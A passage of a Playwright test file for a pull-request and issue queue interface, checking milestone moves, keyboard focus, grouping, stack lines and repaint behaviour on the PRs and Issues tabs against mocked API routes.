  await fresh.click('#pr-refresh');
  await asked;
  const pick = fresh.locator('[data-group="mentioned"] select.milestone[data-move="66"]');
  await pick.selectOption('Needed soon');
  await fresh.locator('[data-group="mentioned"] .move-to button').click();
  release();
  // The select shows the pick before any repaint, so what tells is the read.
  const late = new Promise((r) => { setTimeout(() => r('no read after the Move'), 5000); });
  assert.equal(await Promise.race([readAgain.then(() => 'read again'), late]), 'read again');
  await fresh.waitForFunction(() => document.querySelector('[data-group="mentioned"] select.milestone[data-move="66"]')?.value === 'Needed soon');
  assert.equal(reads, 2, 'the one out, and one after the Move');
  await fresh.close();
});

// The keyboard follows a Move on the PR #N tab as on the Issues tab, and the
// row is still in its part, which holds it whatever its milestone. Until
// 2026-11-17 the follow returned at once there, since the tab was not
// `issues`, and focus fell to the page.
test('the keyboard follows a Move on the PR #N tab, in Mentions and in Closes', { skip }, async () => {
  const fiftyEight = ISSUES.issues.find((i) => i.number === 58);
  const { fresh } = await issuesPage({ ...ISSUES, mentions: [SIXTY_SIX] },
    [...MENTIONS_66, { number: 58, url: fiftyEight.url, closes: true, title: fiftyEight.title }]);
  await fresh.route('**/api/issue/milestone', (r) => r.fulfill({ json: { ok: true } }));
  await fresh.route('**/api/issues', (r) => r.fulfill({ json: with66On(4) }));
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  for (const [part, number, to] of [['mentioned', 66, 'Needed soon'], ['closes', 58, 'Not urgent']]) {
    await fresh.locator(`[data-group="${part}"] .item[data-issue="${number}"] .disclose`).click();
    const pick = `[data-group="${part}"] select.milestone[data-move="${number}"]`;
    await fresh.locator(pick).selectOption(to);
    await fresh.locator(`[data-group="${part}"] .issue-body .move-to button`).click();
    await fresh.waitForFunction((s) => document.activeElement?.matches?.(s), pick, { timeout: 5000 });
  }
  await fresh.close();
});

// A mention is the pull request's repository's, and the listing is the one
// prcoder is in; with the two different, upstream's #66 is not the listing's
// #66 -- including before the page knows its own repository's name.
test('a mention from another repository is not drawn as the listed issue of the same number', { skip }, async () => {
  const url = 'https://github.com/upstream/prcoder/issues/66';
  const { fresh } = await issuesPage({ ...ISSUES, mentions: [
    { number: 66, url, title: 'Upstream\'s sixty-six', kind: 'issue', state: 'OPEN', updatedAt: '2026-10-09T00:00:00Z' }] },
  [{ number: 66, url, closes: false }], null);
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  const row = fresh.locator('[data-group="mentioned"] .item');
  assert.equal(await row.locator('.text').textContent(), 'Upstream\'s sixty-six');
  assert.equal(await row.locator('.tag.issue').getAttribute('href'), url);
  assert.equal(await row.locator('button.disclose').count(), 0, 'no body: it is not the listed #66');
  await fresh.close();
});

// The halves' split, where the PRs tab's tests begin: about half of
// Firefox's time on CI either side (#213). Every test that uses the shared
// `page` has to stay above it.
secondHalf();

// The PRs tab: the repository's open pull requests, grouped by
// milestone as the issues are, each row carrying what picking the next one
// turns on. The listing is the fixture repository's, with the pull request on
// screen (#12) among them; dates are read against the page's clock, which
// `clock` holds at a fixed day so the ages and `new` are what the test says.
const NOW = Date.parse('2026-10-19T12:00:00Z');
const pullOf = (over) => ({
  isDraft: false, isCrossRepository: false, baseRefName: 'main', author: 'gaurav', labels: [], reviewDecision: null,
  viewed: { p: 0, full: false, label: '0 of 2 files, 0 of 20 changed lines viewed' }, closes: [], lead: '', body: '', ...over,
});
const PULLS = {
  milestones: [
    { number: 1, title: 'v1.0', dueOn: '2026-10-14T00:00:00Z', description: '', closed: false,
      counts: { pulls: { open: 2, merged: 1, closed: 1 }, issues: { open: 9, closed: 3 } } },
    { number: 4, title: 'Needed soon', dueOn: null, description: 'Work that should land soon.', closed: false },
    { number: 3, title: 'Not urgent', dueOn: null, description: '', closed: false },
  ],
  pulls: [
    pullOf({ number: 12, title: pr.title, url: pr.url, headRefName: 'topic', createdAt: '2026-10-01T00:00:00Z', updatedAt: '2026-10-18T12:00:00Z',
      additions: 300, deletions: 20, changedFiles: 6, lines: 320, merge: 'ready', milestone: 1, labels: ['enhancement'],
      viewed: { p: 0.5, full: false, label: '3 of 6 files, 160 of 320 changed lines viewed' }, lead: 'The first paragraph of twelve.', body: 'The first paragraph of twelve.\n\n- [ ] a box' }),
    // Built on #12, so its stack line names #12 and the by-stack list nests it.
    pullOf({ number: 20, title: 'A small fix', url: `${REPO}/pull/20`, headRefName: 'fix', baseRefName: 'topic', createdAt: '2026-10-17T00:00:00Z', updatedAt: '2026-10-17T00:00:00Z',
      additions: 4, deletions: 1, changedFiles: 1, lines: 5, merge: 'conflicts', reviewDecision: 'APPROVED', milestone: 1, author: 'copilot' }),
    // Built on a branch with no open pull request, so its stack line asks git
    // what that is built on (BELOW answers), as the PR pane's Stack tab would.
    pullOf({ number: 30, title: 'An old draft', url: `${REPO}/pull/30`, headRefName: 'old', baseRefName: 'gone', createdAt: '2026-01-01T00:00:00Z', updatedAt: '2026-02-01T00:00:00Z',
      additions: 1500, deletions: 10, changedFiles: 40, lines: 1510, merge: 'draft', isDraft: true, milestone: null,
      closes: [{ number: 5, url: `${REPO}/issues/5`, title: 'The old thing', milestone: 'Not urgent' }], lead: 'Still **being** written, in `old.js`, for #5. ~Soon.~' }),
  ],
  total: 3, listed: 3, age: 3_600_000,
};
const BELOW = { branch: 'gone', names: ['older'], toDefault: true };
// The count badge written `(N)`, as groupsOf has it.
const pullGroupsOf = (p) => p.$$eval('#queue-body .fold.milestone', (gs) => gs.map((g) => {
  const line = g.querySelector('h3').cloneNode(true);
  for (const c of line.querySelectorAll('.count')) c.textContent = `(${c.textContent})`;
  return `${g.dataset.group}|${line.textContent.replace(/\s+/g, ' ').trim()}|${g.open ? 'open' : 'closed'}|${[...g.querySelectorAll('.item')].map((i) => i.dataset.pull).join(',')}`;
}));

// A row's milestone chip (pullMilestone in queue.js): every row's opens the
// one picker, `pull-milestone`, which the row pressed last holds.
const chipOf = (n) => `.item[data-pull="${n}"] .pull-ms`;
const PULL_POP = popOf('pull-milestone');
const openChip = async (p, n) => {
  await p.locator(chipOf(n)).click();
  await p.waitForSelector(`${PULL_POP}:popover-open`);
};
/** The open list as it reads: a suggestion's label, then each row's text. */
const chipRows = (p) => p.$$eval(`${PULL_POP} .picker-group-label, ${PULL_POP} [role=option]`, (els) => els.map((e) => (
  e.matches('[role=option]') ? `${e.querySelector('.picker-text').textContent}${e.getAttribute('aria-disabled') ? ' [off]' : ''}${e.getAttribute('aria-current') ? ' [on]' : ''}` : `(${e.textContent})`)));
const pickChip = async (p, n, key) => {
  await openChip(p, n);
  await p.locator(`${PULL_POP} [role=option][data-key="${key}"]`).click();
};

/**
 * A page on the PRs tab with `listing` answered, counting what the route was
 * asked: the page's own `false` as it opens, then the visit's `true` when the
 * listing is stale.
 */
async function pullsPage(listing = PULLS, { stale = true } = {}) {
  const fresh = await newPage({ clock: true, below: BELOW });
  await fresh.clock.setFixedTime(NOW);
  const typed = [];
  await fresh.routeWebSocket('**/pty', (ws) => ws.onMessage((m) => {
    const msg = JSON.parse(m);
    if (msg.type === 'input') typed.push(msg.data);
  }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder', queue: [] } }));
  let queue = [];
  await fresh.route('**/api/queue', (r) => {
    if (r.request().method() === 'PUT') queue = r.request().postDataJSON().items.map((i) => ({ ...i, issueUrl: i.issue ? `https://github.com/gaurav/prcoder/pull/${i.issue}` : null }));
    return r.fulfill({ json: queue });
  });
  const asked = [];
  await fresh.route('**/api/pulls', (r) => {
    asked.push(r.request().postDataJSON().fresh);
    return r.fulfill({ json: stale ? listing : { ...listing, age: 0 } });
  });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .tab[data-tab="local"]');
  // The rows ask git what a bare base is built on (/api/below) as they are
  // first drawn, and the answer repaints them. With the listing on hand as
  // the page opens, the rows are drawn by the click itself, so a test that
  // took hold of a row right after this returned found it replaced under it
  // (2026-11-08); wait for that answer, and the tick that paints it.
  const below = fresh.waitForResponse('**/api/below', { timeout: 2000 }).catch(() => null);
  await fresh.locator('#queue-body .tab[data-tab="pulls"]').click();
  await fresh.waitForSelector('#queue-body .pull-note');
  await below;
  await fresh.waitForTimeout(100);
  return { fresh, typed, asked };
}

// The count is on the tab as the page opens, from the last listing, with no
// fresh read until someone visits; the visit then reads behind it.
test('the PRs count is on the tab before a visit, from the last listing alone', { skip }, async () => {
  const fresh = await newPage({ clock: true, below: BELOW });
  await fresh.clock.setFixedTime(NOW);
  const asked = [];
  await fresh.route('**/api/pulls', (r) => { asked.push(r.request().postDataJSON().fresh); return r.fulfill({ json: PULLS }); });
  await fresh.reload();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab[data-tab="pulls"]')?.textContent === 'PRs (3)');
  await fresh.waitForTimeout(200);
  assert.deepEqual(asked, [false], 'the last listing, and nothing fresh for a tab nobody is looking at');
  assert.equal(await fresh.locator('#queue-body .pulls-pane').count(), 0);
  await fresh.locator('#queue-body .tab[data-tab="pulls"]').click();
  await fresh.waitForSelector('#queue-body .pull-note');
  await fresh.waitForFunction(() => document.querySelectorAll('#queue-body .item.pull').length === 3);
  assert.deepEqual(asked, [false, true], 'the visit reads behind the hour-old listing');
  await fresh.close();
});

test('the PRs tab groups the open pull requests by milestone, smallest first, with the facts a choice turns on', { skip }, async () => {
  const { fresh, asked } = await pullsPage();
  // The last listing as the page opened, then a fresh one behind the visit,
  // since the last was an hour old.
  await fresh.waitForFunction(() => document.querySelector('#queue-body .pull-note')?.textContent === 'Read 1 hour ago');
  assert.deepEqual(asked, [false, true]);
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="pulls"]').textContent(), 'PRs (3)');
  // None first, to triage, then releases, then the buckets; only the first
  // with a pull request starts open; smallest first within a group; an empty
  // one is drawn.
  assert.deepEqual(await pullGroupsOf(fresh), [
    'p:none|No milestone (1) to triage|open|30', 'p:1|v1.0 (2) 9 issues 1 merged due 5 days ago|closed|20,12', 'p:4|Needed soon (0)|closed|', 'p:3|Not urgent (0)|closed|']);
  assert.equal(await fresh.locator('[data-group="p:none"].untriaged summary .triage').textContent(), 'to triage');
  assert.equal(await fresh.locator('[data-group="p:4"] summary a').getAttribute('title'), 'Work that should land soon.');
  // The Issues tab's line: the count's badge in pull requests, then the pie of
  // the whole milestone, issues too, with the one closed unmerged left out.
  assert.equal(await fresh.locator('[data-group="p:1"] summary .count').getAttribute('title'), '2 open pull requests listed');
  assert.equal(await fresh.locator('[data-group="p:1"] summary .breakdown').getAttribute('title'), '4 of 15 done: 1 pull request merged, 3 issues closed');
  assert.equal(await fresh.locator('[data-group="p:1"] summary .other-kind').textContent(), '9 issues', 'the other kind, here issues');
  assert.equal(await fresh.locator('[data-group="p:1"] summary .merged').textContent(), '1 merged');
  // A row: the tinted PR chip, the title, the size as GitHub bands it with
  // the counts on hover, the merge word, the review, the author, labels,
  // the pie, and the two ages; the one on screen is marked and has no Switch.
  const twelve = fresh.locator('.item[data-pull="12"]');
  const twenty = fresh.locator('.item[data-pull="20"]');
  assert.equal(await twelve.locator('.tag.pull').textContent(), 'PR #12');
  assert.equal(await twelve.locator('.tag.pull').getAttribute('href'), pr.url);
  assert.equal(await twelve.locator('.text').textContent(), pr.title);
  assert.equal(await twelve.locator('a.text').count(), 0, 'the chip is the one link to GitHub');
  assert.equal(await twelve.locator('.size').textContent(), 'L');
  assert.equal(await twelve.locator('.size').getAttribute('title'), '+300 −20 · 6 files');
  assert.equal(await twelve.locator('.pr-merge').textContent(), 'ready');
  assert.equal(await twelve.locator('.who').textContent(), 'gaurav');
  assert.deepEqual(await twelve.locator('.tag.label').allTextContents(), ['enhancement']);
  assert.equal(await twelve.locator('.mark').getAttribute('aria-label'), '3 of 6 files, 160 of 320 changed lines viewed');
  assert.deepEqual(await twelve.locator('.age').allTextContents(), ['opened 18 days ago', 'updated 1 day ago']);
  // Dots between plain words only: none beside the size chip, the label or the pie.
  assert.equal(await twelve.locator('.pr-facts').evaluate((f) => [...f.children].map((c) => c.textContent).join(' ')),
    'ready L  enhancement gaurav · opened 18 days ago · updated 1 day ago');   // the pie is the blank
  assert.equal(await twelve.locator('.pr-lead').textContent(), 'The first paragraph of twelve.');
  // What it is built on, after the title: the default branch, or the pull
  // requests under it nearest first and then the branch, each #N a link.
  assert.equal(await twelve.locator('.pr-stack').textContent(), 'on main');
  assert.equal(await twenty.locator('.pr-stack').textContent(), 'on #12 › main');
  assert.equal(await twenty.locator('.pr-stack a').getAttribute('href'), pr.url);
  assert.equal(await twenty.locator('.pr-stack a').getAttribute('title'), pr.title);
  // A stack stands out where `on main` stays quiet: its #N is the row's tinted chip.
  assert.equal(await twenty.locator('.pr-stack.stacked a.tag.pull').count(), 1, 'a stacked line has its #N as a chip');
  assert.equal(await twelve.locator('.pr-stack.stacked, .pr-stack .tag').count(), 0, '`on main` stays plain');
  // A bare base: the row asks git what it is built on, and draws the answer.
  await fresh.waitForFunction(() => document.querySelector('.item[data-pull="30"] .pr-stack')?.textContent === 'on gone › older › main');
  // v1.0 starts folded behind No milestone. git's answers about bare branches
  // repaint the tab as they land, the last one after the PR list does, and in
  // Chromium a fold clicked just before such a repaint is drawn shut again; so
  // the click is made until it holds. A single click again once #171 is fixed.
  for (let i = 0; i < 10; i++) {
    if (!await fresh.evaluate(() => document.querySelector('[data-group="p:1"]').open)) await fresh.locator('[data-group="p:1"] summary .count').click();
    await fresh.waitForTimeout(100);
  }
  assert.equal(fresh.belowAsked.branch, 'gone');
  assert.equal(await twelve.locator('.tag.here').count(), 1);
  assert.equal(await twelve.locator('.pr-go').count(), 0, 'the one on screen is not offered a Switch');
  assert.equal(await twelve.getAttribute('aria-current'), 'true');
  assert.deepEqual(await twenty.locator('.size, .pr-merge, .pr-review, .who, .tag.new').allTextContents(), ['conflicts', 'approved', 'XS', 'new', 'copilot']);
  assert.equal(await twenty.locator('.pr-merge').evaluate((m) => getComputedStyle(m).backgroundColor), 'rgba(0, 0, 0, 0)', 'conflicts is coloured text, not a badge');
  const due = await fresh.locator('[data-group="p:1"] summary .due').evaluate((d) => { const s = getComputedStyle(d); return { backgroundColor: s.backgroundColor, borderTopLeftRadius: s.borderTopLeftRadius }; });
  assert.notEqual(due.backgroundColor, 'rgba(0, 0, 0, 0)', 'an overdue milestone is a badge');
  assert.ok(parseFloat(due.borderTopLeftRadius) >= 9, `and a round one, ${due.borderTopLeftRadius}`);
  assert.equal(await twenty.locator('.size').getAttribute('class'), 'size xs', 'the band is its class, for the colour');
  assert.equal(await twenty.locator('.pr-go').textContent(), 'Switch');
  assert.equal(await twenty.locator('.pr-go').isDisabled(), false);
  // Switch sits after the title and its stack line, in sight; only ▶ and ↓ wait on hover.
  assert.equal(await twenty.locator('.text + .pr-stack + .pr-go').count(), 1, 'Switch follows the title and the stack line');
  // Then the row's milestone, as a chip: Switch once, nothing to open, and no
  // second link to GitHub.
  assert.equal(await twenty.locator('.pr-go + .pull-ms').count(), 1, 'the milestone chip follows Switch');
  assert.equal(await twelve.locator('.tag.here + .pull-ms').count(), 1, 'and `here` on the one on screen');
  assert.equal(await fresh.locator('#queue-body .pull-groups').locator('.disclose, .issue-body, .open-issue, select.milestone').count(), 0, 'a row does not open');
  assert.equal(await twenty.locator('.pr-go').count(), 1);
  // By milestone the group's line names it, so a dated one's chip is when it
  // is due, with the title on hover; the one on none says so, in the triage yellow.
  assert.equal(await twenty.locator('.pull-ms .picker-value').textContent(), 'due 5 days ago');
  assert.match(await twenty.locator('.pull-ms').getAttribute('title'), /^v1\.0, .*2026.*\. Move #20 to another milestone$/);
  assert.equal(await twenty.locator('.pull-ms').getAttribute('aria-label'), 'milestone of pull request #20, v1.0: due 5 days ago');
  assert.equal(await twenty.locator('.pull-ms .picker-detail').count(), 0);
  assert.equal(await styleOf(fresh, chipOf(20), 'color'), await styleOf(fresh, '.item[data-pull="20"] .pr-merge', 'color'), 'overdue is the red conflicts is');
  assert.equal(await twenty.locator('.actions .pr-go').count(), 0);
  assert.equal(await twenty.locator('.pr-go').evaluate((b) => getComputedStyle(b).opacity), '1');
  assert.equal(await twenty.locator('.actions').evaluate((a) => getComputedStyle(a).opacity), '0', '▶ and ↓ still wait on hover');
  // The facts on a line of their own under the title, with ▶ ↓ on the title's
  // line: put after the facts in the row they wrapped onto a line of their own.
  // Measured against the PR #N chip, which always starts the row: the title
  // is inline text, whose box rises above the chips on its line.
  const box = async (sel) => twenty.locator(sel).boundingBox();
  const chip = await box(':scope > .tag.pull');
  assert.ok((await box('.pr-facts')).y > chip.y + 10, 'the facts sit under the title');
  assert.ok(Math.abs((await box('.actions')).y - chip.y) < 8, '▶ and ↓ share the title line');
  // A title too long for the line wraps beside the chip, with Switch after its
  // last word; as a flex item of its own it took a line under the chip.
  await twenty.locator('.text').evaluate((t) => { t.textContent = 'A long title '.repeat(20); });
  assert.ok((await box('.text')).y < chip.y + 10, 'the long title starts beside the chip');
  assert.ok(Math.abs((await box('.actions')).y - chip.y) < 8, '▶ and ↓ stay on the first line');
  assert.ok((await box('.pr-go')).y > chip.y + 10, 'Switch follows the wrapped title');
  // An old draft on no milestone: not dimmed. The issues it closes are under
  // its lead, each linked, with the issue's milestone since it is not the
  // pull request's own.
  const thirty = fresh.locator('.item[data-pull="30"]');
  assert.equal(await thirty.locator('.text').evaluate((t) => getComputedStyle(t).opacity), '1');
  assert.deepEqual(await thirty.locator('.size, .pr-merge').allTextContents(), ['draft', 'XXL']);
  assert.equal(await thirty.locator('.pull-closes').textContent(), 'Closes #5 The old thing (Not urgent)');
  assert.equal(await thirty.locator('.pull-closes a').getAttribute('href'), `${REPO}/issues/5`);
  assert.equal(await twelve.locator('.pull-closes').count(), 0, 'nothing closed, no line');
  // Its lead is drawn as the opened description is, not as its markdown.
  assert.equal(await thirty.locator('.pr-lead').innerHTML(),
    `Still <strong>being</strong> written, in <code>old.js</code>, for <a href="https://github.com/gaurav/prcoder/issues/5" target="_blank" rel="noopener">#5</a>. <del>Soon.</del>`);
  // Dim, as it is in the opened description. Outside .md only this tab's own rule says so.
  const colourOf = (l) => l.evaluate((n) => getComputedStyle(n).color);
  assert.notEqual(await colourOf(thirty.locator('.pr-lead del')), await colourOf(thirty.locator('.pr-lead')));
  // The order and the grouping are the two selects, remembered across a reload.
  await fresh.locator('#queue-body select.pull-sort').selectOption('largest');
  assert.deepEqual((await pullGroupsOf(fresh))[1], 'p:1|v1.0 (2) 9 issues 1 merged due 5 days ago|open|12,20');
  await fresh.locator('#queue-body select.pull-group').selectOption('none');
  assert.equal(await fresh.locator('#queue-body .fold.milestone').count(), 0);
  const listed = () => fresh.locator('#queue-body .item.pull').evaluateAll((ls) => ls.map((l) => `${l.dataset.pull}:${l.style.getPropertyValue('--depth')}`));
  assert.deepEqual(await listed(), ['30:0', '12:0', '20:0']);
  // With no group's line to say it, the chip is the title and then the date.
  assert.equal(await fresh.locator(`${chipOf(12)} .picker-value`).textContent(), 'v1.0');
  assert.equal(await fresh.locator(`${chipOf(12)} .picker-detail`).textContent(), 'due 5 days ago');
  assert.equal(await fresh.locator(chipOf(12)).getAttribute('aria-label'), 'milestone of pull request #12: v1.0, due 5 days ago');
  assert.equal(await fresh.locator(`${chipOf(30)}.untriaged .picker-value`).textContent(), 'No milestone');
  // By stack: one list in the switcher's order, #20 a step in under #12, the
  // one it is built on, without a stack line (the indent says it).
  await fresh.locator('#queue-body select.pull-group').selectOption('stack');
  assert.deepEqual(await listed(), ['30:0', '12:0', '20:1']);
  assert.equal(await fresh.locator('.item[data-pull="20"] .pr-stack').count(), 0, 'no stack line at a depth');
  assert.equal(await fresh.locator('.item[data-pull="12"] .pr-stack').count(), 1, 'a root keeps its line');
  assert.equal(await fresh.locator('.item[data-pull="20"]').evaluate((l) => getComputedStyle(l).marginLeft), '16px');
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .tab[data-tab="local"]');
  await fresh.locator('#queue-body .tab[data-tab="pulls"]').click();
  await fresh.waitForSelector('#queue-body .item.pull');
  assert.equal(await fresh.locator('#queue-body select.pull-sort').inputValue(), 'largest');
  assert.equal(await fresh.locator('#queue-body select.pull-group').inputValue(), 'stack');
  await fresh.close();
});

// GitHub's `ready` is ready to merge into the base, which for #20 is #12's
// branch: the row says `stacked (1)` instead, and the search finds it by that.
test('a ready pull request built on another reads `stacked (N)`, and the search finds it by its word', { skip }, async () => {
  const { fresh } = await pullsPage({ ...PULLS, pulls: PULLS.pulls.map((p) => (p.number === 20 ? { ...p, merge: 'ready' } : p)) });
  const word = (n) => fresh.locator(`.item[data-pull="${n}"] .pr-merge`);
  assert.equal(await word(20).textContent(), 'stacked (1)');
  assert.equal(await word(20).getAttribute('class'), 'pr-merge stacked');
  assert.equal(await word(12).textContent(), 'ready', 'one on the default branch is still ready');
  const search = fresh.locator('#queue-pull-search');
  await search.fill('stacked');
  assert.equal(await fresh.locator('#queue-body .tab[data-tab="pulls"]').textContent(), 'PRs (1)');
  assert.deepEqual(await fresh.locator('#queue-body .item.pull').evaluateAll((ls) => ls.map((l) => l.dataset.pull)), ['20']);
  await search.fill('ready');
  assert.deepEqual(await fresh.locator('#queue-body .item.pull').evaluateAll((ls) => ls.map((l) => l.dataset.pull)), ['12'], 'and `ready` only the one that is');
  await fresh.close();
});

// A move made while a read is out: that read was sent before the write, so
// another follows it rather than the move being dropped (until 2026-10-21 the
// row sat in its old group until the next ⟳).
test('a move made while the pull requests are being read is read again after', { skip }, async () => {
  const { fresh } = await pullsPage(PULLS, { stale: false });
  let release;
  const held = new Promise((r) => { release = r; });
  const reads = [];
  await fresh.route('**/api/pulls', async (r) => {
    reads.push(r.request().postDataJSON().fresh);
    if (reads.length === 1) await held;
    return r.fulfill({ json: { ...PULLS, age: 0 } });
  });
  await fresh.route('**/api/pull/milestone', (r) => r.fulfill({ json: { ok: true } }));
  await fresh.locator('#queue-body .pull-reload').click();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .pull-note')?.textContent.includes('updating'));
  await pickChip(fresh, 30, '4');
  await fresh.waitForTimeout(200);
  assert.deepEqual(reads, [true], 'nothing new while the first is out');
  release();
  await fresh.waitForFunction(() => !document.querySelector('#queue-body .pull-note')?.textContent.includes('updating'));
  await fresh.waitForTimeout(200);
  assert.deepEqual(reads, [true, true], 'and one more after it');
  await fresh.close();
});

// A press on the title selects it, and only the grip drags: see the Issues tab's.
test('a pull request row\'s title can be selected, and it has a grip only by milestone', { skip }, async () => {
  const { fresh } = await pullsPage(PULLS, { stale: false });
  await noToast(fresh);
  const row = fresh.locator('.item[data-pull="30"]');
  assert.equal(await row.getAttribute('draggable'), null);
  assert.equal(await row.locator('.grip').getAttribute('draggable'), 'true');
  await row.scrollIntoViewIfNeeded();
  const box = await row.locator('.text').boundingBox();
  await fresh.mouse.move(box.x + 2, box.y + 8);
  await fresh.mouse.down();
  await fresh.mouse.move(box.x + 60, box.y + 8, { steps: 5 });
  await fresh.mouse.up();
  assert.ok((await fresh.evaluate(() => getSelection().toString())).length > 3);
  await fresh.locator('.pull-controls .pull-group').selectOption('none');
  assert.equal(await row.locator('.grip').count(), 0, 'one list has no line to drop it on');
  await fresh.locator('.pull-controls .pull-group').selectOption('milestone');
  await fresh.close();
});

test('a pull request\'s grip moves it, and its link\'s drag does not', { skip: skip || (engineName === 'firefox' && 'dragTo sends Firefox no drag events') }, async () => {
  // One row, in a pane tall enough that its group's line and the next are
  // both on screen before the press (tallQueue): a row is three lines tall.
  // Until 2026-11-08 the test scrolled the list by a fixed 100px instead,
  // which was right while the strip scrolled with the rows and put both out
  // of view once it stayed put.
  const { fresh } = await pullsPage({ ...PULLS, pulls: PULLS.pulls.filter((p) => p.number === 30) }, { stale: false });
  await noToast(fresh);
  await tallQueue(fresh);
  const moves = [];
  await fresh.route('**/api/pull/milestone', (r) => { moves.push(r.request().postDataJSON()); return r.fulfill({ json: { ok: true } }); });
  const row = fresh.locator('.item[data-pull="30"]');
  const next = fresh.locator('.pull-groups [data-group]').nth(1);
  const milestone = await next.locator('summary a').first().textContent();
  await row.locator('.tag.pull').dragTo(next.locator('summary'));
  await row.locator('.grip').dragTo(fresh.locator('[data-group="p:none"] summary'));
  const read = fresh.waitForResponse('**/api/pulls');
  await row.locator('.grip').dragTo(next.locator('summary'));
  await read;
  assert.deepEqual(moves, [{ number: 30, milestone }]);
  await fresh.close();
});

// As on the Issues tab, but for Switch: focus on it holds nothing, so the row
// can say `here` once the checkout's poll lands.
test('a pull request listing landing with a row\'s drag in use waits, and one landing with its milestone list open or the focus on Switch does not', { skip }, async () => {
  const { fresh } = await pullsPage(PULLS, { stale: false });
  const retitled = (tag) => ({ ...PULLS, age: 0, pulls: PULLS.pulls.map((p) => ({ ...p, title: `${p.title} ${tag}` })) });
  const title = fresh.locator('.item[data-pull="30"] .text');
  const land = async (tag) => {
    await fresh.route('**/api/pulls', (r) => r.fulfill({ json: retitled(tag) }));
    const landed = fresh.waitForResponse('**/api/pulls');
    await fresh.evaluate(() => document.querySelector('#queue-body .pull-reload').click());
    await landed;
    await fresh.evaluate(() => new Promise((res) => setTimeout(res, 50)));
  };
  const held = (sel) => fresh.evaluate((s) => { window.held = document.querySelector(s); }, sel);

  // The chip's list open: the listing is drawn under it, since the list is on
  // <body>, and the list stays open with the caret in its search field. An
  // issue row's select holds the repaint back; this does not need to.
  await openChip(fresh, 30);
  await fresh.locator(`${PULL_POP} .picker-search`).fill('need');
  await land('one');
  assert.ok((await title.textContent()).endsWith('one'));
  assert.equal(await fresh.locator(`${PULL_POP}:popover-open`).count(), 1, 'still open');
  assert.equal(await fresh.evaluate(() => document.activeElement.className), 'picker-search');
  assert.deepEqual(await chipRows(fresh), ['Needed soon']);
  assert.equal(await fresh.locator(chipOf(30)).getAttribute('aria-expanded'), 'true', 'on the chip drawn since');
  // A search that leaves the row out takes the list with it.
  await fresh.keyboard.press('Escape');
  await openChip(fresh, 30);
  await fresh.locator('#queue-pull-search').evaluate((b) => { b.value = 'copilot'; b.dispatchEvent(new Event('input', { bubbles: true })); });
  await fresh.waitForFunction((sel) => !document.querySelector(`${sel}:popover-open`), PULL_POP);
  await fresh.locator('#queue-pull-search').fill('');
  await fresh.evaluate(() => document.activeElement?.blur());

  // Nor does a poll that brings news repaint the tab under its order or
  // grouping select, which would close the select mid-choice.
  for (const control of ['.pull-sort', '.pull-group']) {
    await fresh.locator(`#queue-body ${control}`).focus();
    await held(`#queue-body ${control}`);
    await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, nameWithOwner: 'gaurav/prcoder',
      queue: [{ text: `news ${control}`, done: false, issue: null, deleted: false }] } }));
    const polled = fresh.waitForResponse('**/api/status');
    await fresh.evaluate(() => document.getElementById('pr-refresh').click());
    await polled;
    await fresh.waitForTimeout(200);
    assert.equal(await fresh.evaluate(() => window.held.isConnected), true, control);
    await fresh.evaluate(() => document.activeElement.blur());
  }

  // Focus on Switch holds nothing.
  await fresh.locator('.item[data-pull="30"] .pr-go').focus();
  await land('two');
  assert.ok((await title.textContent()).endsWith('two'));
  await fresh.evaluate(() => document.activeElement?.blur());

  // Nor does focus on a chip that is not the picker's, and the repaint hands
  // the focus to that row's new chip: on <body> it was lost, and ↓ did nothing.
  // #20 is in v1.0, folded until opened, and opened only once its toggle
  // event is in: the <details> opens at the click, but the fold is kept open
  // across a repaint by that event, which comes a task later, and a listing
  // landing before it drew the group folded and the chip unfocusable. #30
  // holds the picker.
  const toggled = fresh.evaluate(() => new Promise((res) => document.querySelector('[data-group="p:1"]').addEventListener('toggle', res, { once: true })));
  await fresh.locator('[data-group="p:1"] summary .count').click();
  await toggled;
  await fresh.locator(chipOf(20)).focus();
  await held(chipOf(20));
  await land('focus');
  assert.ok((await title.textContent()).endsWith('focus'));
  assert.equal(await fresh.evaluate(() => window.held.isConnected), false, 'the chip was drawn again');
  assert.equal(await fresh.evaluate((s) => document.activeElement === document.querySelector(s), chipOf(20)), true, 'and its new one has the focus');
  await fresh.keyboard.press('ArrowDown');
  await fresh.waitForSelector(`${PULL_POP}:popover-open`);
  await fresh.keyboard.press('Escape');
  await fresh.evaluate(() => document.activeElement?.blur());

  // A drag: the row stays until its dragend, whose event needs the row there.
  await held('.item[data-pull="30"] .grip');
  await fresh.evaluate(() => window.held.dispatchEvent(new DragEvent('dragstart', { bubbles: true, dataTransfer: new DataTransfer() })));
  await land('three');
  assert.equal(await fresh.evaluate(() => window.held.isConnected), true);
  assert.ok(!(await title.textContent()).endsWith('three'));
  await fresh.evaluate(() => { window.held.dispatchEvent(new DragEvent('dragend', { bubbles: true })); });
  assert.ok((await title.textContent()).endsWith('three'));
  await fresh.close();
});

// As on the Issues tab: what starts folded is chosen on the first listing, and
// a milestone a later one brings -- made on GitHub since -- joins the rest
// folded rather than drawn open among them.
test('a milestone a later pull request listing brings starts folded', { skip }, async () => {
  const { fresh } = await pullsPage(PULLS, { stale: false });
  const later = { ...PULLS, age: 0, milestones: [...PULLS.milestones, { number: 7, title: 'Made since', dueOn: null, description: '', closed: false }],
    pulls: PULLS.pulls.map((p) => (p.number === 20 ? { ...p, milestone: 7 } : p)) };
  await fresh.route('**/api/pulls', (r) => r.fulfill({ json: later }));
  const landed = fresh.waitForResponse('**/api/pulls');
  await fresh.locator('#queue-body .pull-reload').click();
  await landed;
  await fresh.waitForFunction(() => document.querySelector('[data-group="p:7"]'));
  assert.deepEqual((await pullGroupsOf(fresh)).map((g) => g.split('|').filter((_, i) => i !== 1).join('|')),
    ['p:none|open|30', 'p:1|closed|12', 'p:7|closed|20', 'p:4|closed|', 'p:3|closed|']);
  await fresh.close();
});

test('a fresh listing is not read again within a minute, and ⟳ reads one whatever its age', { skip }, async () => {
  const { fresh, asked } = await pullsPage(PULLS, { stale: false });
  await fresh.waitForTimeout(200);
